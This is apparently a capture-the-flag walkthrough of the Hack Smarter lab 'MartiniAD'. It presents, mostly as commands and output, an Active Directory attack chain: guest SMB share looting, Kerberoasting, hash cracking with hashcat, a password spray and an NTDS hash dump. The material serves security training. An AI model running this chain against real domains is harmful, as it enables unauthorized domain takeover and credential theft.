---
source: Hack Smarter
title: MartiniAD
difficulty: easy
tags: Active Directory, SMB, Kerberoasting
summary: The attacker is able to find sensitive information in accessible shares which allow them to step foot into the domain. Further enumeration allows for finding other users, some of which are kerberoastable. This user shares credentials with a seemingly related account which happens to be an admin. The attacker is able to take advantage of this and compromise the domain.
target: https://www.hacksmarter.org/courses/8da0b008-7692-4c3f-a861-b7a02a536e7b/take
platform: https://www.hacksmarter.org/
---
! An adult beverage company "Martini Bars" recently had a corporate breach and the compliance and risk team dictates they perform a penetration test at one of their branch offices. The Hack Smarter team has been authorized to perform an internal black box pentest. The client has provided you with VPN access to their internal network, but no credentials.

## [01] Port Scan and Service Discovery

```term
$ nmap -sC -sV -vv --max-retries=1 -oN scans/nmap_top1000_tcp.txt 10.1.214.193

PORT     STATE SERVICE       REASON          VERSION

53/tcp   open  domain        syn-ack ttl 126 (generic dns response: SERVFAIL)
88/tcp   open  kerberos-sec  syn-ack ttl 126 Microsoft Windows Kerberos (server time: 2026-12-02 01:51:59Z)
135/tcp  open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp  open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
389/tcp  open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: DRY.MARTINI.BARS, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds? syn-ack ttl 126
464/tcp  open  kpasswd5?     syn-ack ttl 126
593/tcp  open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped    syn-ack ttl 126
3268/tcp open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: DRY.MARTINI.BARS, Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped    syn-ack ttl 126
3389/tcp open  ms-wbt-server syn-ack ttl 126
!!| ssl-cert: Subject: commonName=DC01.DRY.MARTINI.BARS
!!| Issuer: commonName=DC01.DRY.MARTINI.BARS
```

> We get a few hostnames we can add to the /etc/hosts file. 

Looking at the port scan we don't see any abnormal services, it appears to be a pretty standard Active Directory/Windows host. We can jump right into enumerating the machine.

## [02] Enumerating SMB, Finding Initial Creds

With no initial credentials, we can check for any available shares that allow us to connect unauthenticated or with the Guest account.

````term
$ nxc smb DC01.DRY.MARTINI.BARS -u "Guest" -p "" -M spider_plus

SMB         10.1.214.193    445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:None)
SMB         10.1.214.193    445    DC01             [+] DRY.MARTINI.BARS\Guest: 
SPIDER_PLUS 10.1.214.193    445    DC01             [*] Started module spidering_plus with the following options:
SPIDER_PLUS 10.1.214.193    445    DC01             [*]  DOWNLOAD_FLAG: False
SPIDER_PLUS 10.1.214.193    445    DC01             [*]     STATS_FLAG: True
SPIDER_PLUS 10.1.214.193    445    DC01             [*] EXCLUDE_FILTER: ['print$', 'ipc$']
SPIDER_PLUS 10.1.214.193    445    DC01             [*]   EXCLUDE_EXTS: ['ico', 'lnk']
SPIDER_PLUS 10.1.214.193    445    DC01             [*]  MAX_FILE_SIZE: 50 KB
SPIDER_PLUS 10.1.214.193    445    DC01             [*]  OUTPUT_FOLDER: /home/grehaus/.nxc/modules/nxc_spider_plus
SMB         10.1.214.193    445    DC01             [*] Enumerated shares
SMB         10.1.214.193    445    DC01             Share           Permissions            Remark
SMB         10.1.214.193    445    DC01             -----           -----------            ------
SMB         10.1.214.193    445    DC01             ADMIN$                                 Remote Admin
SMB         10.1.214.193    445    DC01             C$                                     Default share
!!SMB         10.1.214.193    445    DC01             IPC$            READ                   Remote IPC
SMB         10.1.214.193    445    DC01             NETLOGON                               Logon server share 
!!SMB         10.1.214.193    445    DC01             notes           READ,WRITE             
SMB         10.1.214.193    445    DC01             SYSVOL                                 Logon server share 
SPIDER_PLUS 10.1.214.193    445    DC01             [+] Saved share-file metadata to "/home/grehaus/.nxc/modules/nxc_spider_plus/10.1.214.193.json".
SPIDER_PLUS 10.1.214.193    445    DC01             [*] SMB Shares:           6 (ADMIN$, C$, IPC$, NETLOGON, notes, SYSVOL)
SPIDER_PLUS 10.1.214.193    445    DC01             [*] SMB Readable Shares:  2 (IPC$, notes)
SPIDER_PLUS 10.1.214.193    445    DC01             [*] SMB Writable Shares:  1 (notes)
SPIDER_PLUS 10.1.214.193    445    DC01             [*] SMB Filtered Shares:  1
SPIDER_PLUS 10.1.214.193    445    DC01             [*] Total folders found:  0
!!SPIDER_PLUS 10.1.214.193    445    DC01             [*] Total files found:    1
SPIDER_PLUS 10.1.214.193    445    DC01             [*] File size average:    129 B
SPIDER_PLUS 10.1.214.193    445    DC01             [*] File size min:        129 B
SPIDER_PLUS 10.1.214.193    445    DC01             [*] File size max:        129 B
```

Using the `spider_plus` mode will crawl all available shares. We can see it found two readable and one writeable share, as well as a single file. Before we connect to the share, we can see what the file is based on the nxc metadata file.

```term
$ cat /home/grehaus/.nxc/modules/nxc_spider_plus/10.1.214.193.json                      

{
    "notes": {
!!        "notes.txt": {
            "atime_epoch": "2026-01-17 10:38:47",
            "ctime_epoch": "2026-01-17 10:38:37",
            "mtime_epoch": "2026-01-20 12:11:00",
            "size": "129 B"
        }
    }
}  
```

Using a tool like `smbclient` we can connect to the share and retrieve the file.

```term
$ smbclient //10.1.214.193/notes -U "Guest"         
Password for [WORKGROUP\Guest]:
Try "help" to get a list of possible commands.
??smb: \> dir
  .                                   D        0  Sat Jan 17 10:38:39 2026
  ..                                DHS        0  Sat Jan 17 10:38:33 2026
!!  notes.txt                           A      129  Sat Jan 17 10:38:47 2026

                7731967 blocks of size 4096. 1641270 blocks available
??smb: \> get notes.txt
getting file \notes.txt of size 129 as notes.txt (0.8 KiloBytes/sec) (average 0.8 KiloBytes/sec)
??smb: \> exit
```

```term
$ cat notes.txt                                                   

- Order more gin for lakeside
- Look for an engagement ring
- Check that notes works from Linux Mint

creds
mprice:xxxxxxxx   
```

Now we can circle back to enumerating shares, since we have initial credentials.

```term
$ nxc smb DC01.DRY.MARTINI.BARS -u 'mprice' -p 'xxxxxxxx' --shares

SMB         10.1.214.193    445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:None)
SMB         10.1.214.193    445    DC01             [+] DRY.MARTINI.BARS\mprice:xxxxxxxx 
SMB         10.1.214.193    445    DC01             [*] Enumerated shares
SMB         10.1.214.193    445    DC01             Share           Permissions            Remark
SMB         10.1.214.193    445    DC01             -----           -----------            ------
SMB         10.1.214.193    445    DC01             ADMIN$                                 Remote Admin
SMB         10.1.214.193    445    DC01             C$                                     Default share
SMB         10.1.214.193    445    DC01             IPC$            READ                   Remote IPC
SMB         10.1.214.193    445    DC01             NETLOGON        READ                   Logon server share 
SMB         10.1.214.193    445    DC01             notes           READ,WRITE             
SMB         10.1.214.193    445    DC01             SYSVOL          READ                   Logon server share 
```

Nothing too interesting here. We have more privileged access but nothing here looks to be a way in, so we must keep looking. We can look for other users in the domain.

```term
$ nxc smb DC01.DRY.MARTINI.BARS -u 'mprice' -p 'xxxxxxxx' --users-export users.txt

SMB         10.1.214.193    445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:None)
SMB         10.1.214.193    445    DC01             [+] DRY.MARTINI.BARS\mprice:xxxxxxxx 
SMB         10.1.214.193    445    DC01             -Username-                    -Last PW Set-       -BadPW- -Description-                                               
SMB         10.1.214.193    445    DC01             Administrator                 2026-01-12 16:00:19 0       Built-in account for administering the computer/domain 
SMB         10.1.214.193    445    DC01             Guest                         <never>             0       Built-in account for guest access to the computer/domain 
SMB         10.1.214.193    445    DC01             krbtgt                        2026-01-17 01:19:20 0       Key Distribution Center Service Account 
SMB         10.1.214.193    445    DC01             mprice                        2026-01-17 16:40:55 0        
SMB         10.1.214.193    445    DC01             athena.t0                     2026-01-20 18:20:44 0        
SMB         10.1.214.193    445    DC01             ATHENA_SVC                    2026-01-20 18:20:32 0        
```

## [03] Finding Kerberoastable Users

Looking at the [Orange Cyber Defense Mind Map](https://orange-cyberdefense.github.io/ocd-mindmaps/img/mindmap_ad_dark_classic_2025.03.excalidraw.svg), we can start to navigate through what we know and don't know. We now have a list of users, as well as initial creds. Navigating through the map we can see our next stop is enumerating what we can with valid credentials. We have already went back and checked for shares and found nothing that stood out, so our next step is to check for kerberoastable users. 

```term
$ impacket-GetUserSPNs -request -dc-ip 10.1.214.193 'DRY.MARTINI.BARS/mprice:xxxxxxxx'

Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

ServicePrincipalName         Name        MemberOf                                                         PasswordLastSet             LastLogon  Delegation
---------------------------  ----------  ---------------------------------------------------------------  --------------------------  ---------  ----------
HTTP/athena.dry.martini.bar  ATHENA_SVC  CN=Remote Management Users,CN=Builtin,DC=DRY,DC=MARTINI,DC=BARS  2026-01-20 12:20:32.856622  <never>



[-] CCache file is not found. Skipping...
!!$krb5tgs$23$*ATHENA_SVC$DRY.MARTINI.BARS$DRY.MARTINI.BARS/ATHENA_SVC*xxxxxxxx
```

We get a hit! We can save this hash and run it against hashcat to see if it will crack.

```term
$ hashcat -a 0 -m 13100 athena_svc.hash /usr/share/wordlists/rockyou.txt

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

!!$krb5tgs$23$*ATHENA_SVC$DRY.MARTINI.BARS$DRY.MARTINI.BARS/ATHENA_SVC*$:xxxxxxxx

Session..........: hashcat
!!Status...........: Cracked
```

We can add these credentials to our list.

## [04] Finding Credential Reuse and pwning the Domain 

Now that we have a new set of credentials, we can password spray again to see if any credentials are reused.

```term
$ nxc smb DC01.DRY.MARTINI.BARS -u users.txt -p 'xxxxxxxx' --continue-on-success

SMB         10.1.214.193    445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:None)
SMB         10.1.214.193    445    DC01             [-] DRY.MARTINI.BARS\Administrator:xxxxxxxx The NETBIOS connection with the remote host timed out.
SMB         10.1.214.193    445    DC01             [-] DRY.MARTINI.BARS\Guest:xxxxxxxx The NETBIOS connection with the remote host timed out.
SMB         10.1.214.193    445    DC01             [-] DRY.MARTINI.BARS\krbtgt:xxxxxxxx The NETBIOS connection with the remote host timed out.
SMB         10.1.214.193    445    DC01             [-] DRY.MARTINI.BARS\mprice:xxxxxxxx The NETBIOS connection with the remote host timed out.
!!SMB         10.1.214.193    445    DC01             [+] DRY.MARTINI.BARS\athena.t0:xxxxxxxx (Pwn3d!)
!!SMB         10.1.214.193    445    DC01             [+] DRY.MARTINI.BARS\ATHENA_SVC:xxxxxxxx
```

We have two accounts, seemingly related, that share the same password. Let's see what the `athena.t0` account can access.

```term
$ nxc smb DC01.DRY.MARTINI.BARS -u 'athena.t0' -p 'xxxxxxxx' --shares  
SMB         10.1.214.193    445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:None)
SMB         10.1.214.193    445    DC01             [+] DRY.MARTINI.BARS\athena.t0:xxxxxxxx (Pwn3d!)
SMB         10.1.214.193    445    DC01             [*] Enumerated shares
SMB         10.1.214.193    445    DC01             Share           Permissions            Remark
SMB         10.1.214.193    445    DC01             -----           -----------            ------
!!SMB         10.1.214.193    445    DC01             ADMIN$          READ,WRITE             Remote Admin
SMB         10.1.214.193    445    DC01             C$              READ,WRITE             Default share
SMB         10.1.214.193    445    DC01             IPC$            READ                   Remote IPC
SMB         10.1.214.193    445    DC01             NETLOGON        READ,WRITE             Logon server share 
SMB         10.1.214.193    445    DC01             notes           READ,WRITE             
SMB         10.1.214.193    445    DC01             SYSVOL          READ,WRITE             Logon server share 
```

We have full privileges to the `ADMIN$` share. We can verify we have compromised the domain by seeing if we can extract user hashes.

```term
$ nxc smb DC01.DRY.MARTINI.BARS -u 'athena.t0' -p 'xxxxxxxx' --ntds

SMB         10.1.214.193    445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:None)
SMB         10.1.214.193    445    DC01             [+] DRY.MARTINI.BARS\athena.t0:xxxxxxxx (Pwn3d!)
SMB         10.1.214.193    445    DC01             [+] Dumping the NTDS, this could take a while so go grab a redbull...
!!SMB         10.1.214.193    445    DC01             Administrator:500:aad3b435b51404eeaad3b435b51404ee::::
!!SMB         10.1.214.193    445    DC01             Guest:501:aad3b435b51404eeaad3b435b51404ee::::
!!SMB         10.1.214.193    445    DC01             krbtgt:502:aad3b435b51404eeaad3b435b51404ee::::
!!SMB         10.1.214.193    445    DC01             DRY.MARTINI.BARS\mprice:1104:aad3b435b51404eeaad3b435b51404ee::::
!!SMB         10.1.214.193    445    DC01             DRY.MARTINI.BARS\athena.t0:1105:aad3b435b51404eeaad3b435b51404ee::::
!!SMB         10.1.214.193    445    DC01             DRY.MARTINI.BARS\ATHENA_SVC:1106:aad3b435b51404eeaad3b435b51404ee::::
!!SMB         10.1.214.193    445    DC01             DC01$:1000:aad3b435b51404eeaad3b435b51404ee::::
SMB         10.1.214.193    445    DC01             [+] Dumped 7 NTDS hashes to /home/grehaus/.nxc/logs/ntds/DC01_10.1.214.193_2026-12-01_205713.ntds of which 6 were added to the database
SMB         10.1.214.193    445    DC01             [*] To extract only enabled accounts from the output file, run the following command: 
SMB         10.1.214.193    445    DC01             [*] grep -iv disabled /home/grehaus/.nxc/logs/ntds/DC01_10.1.214.193_2026-12-01_205713.ntds | cut -d ':' -f1
```
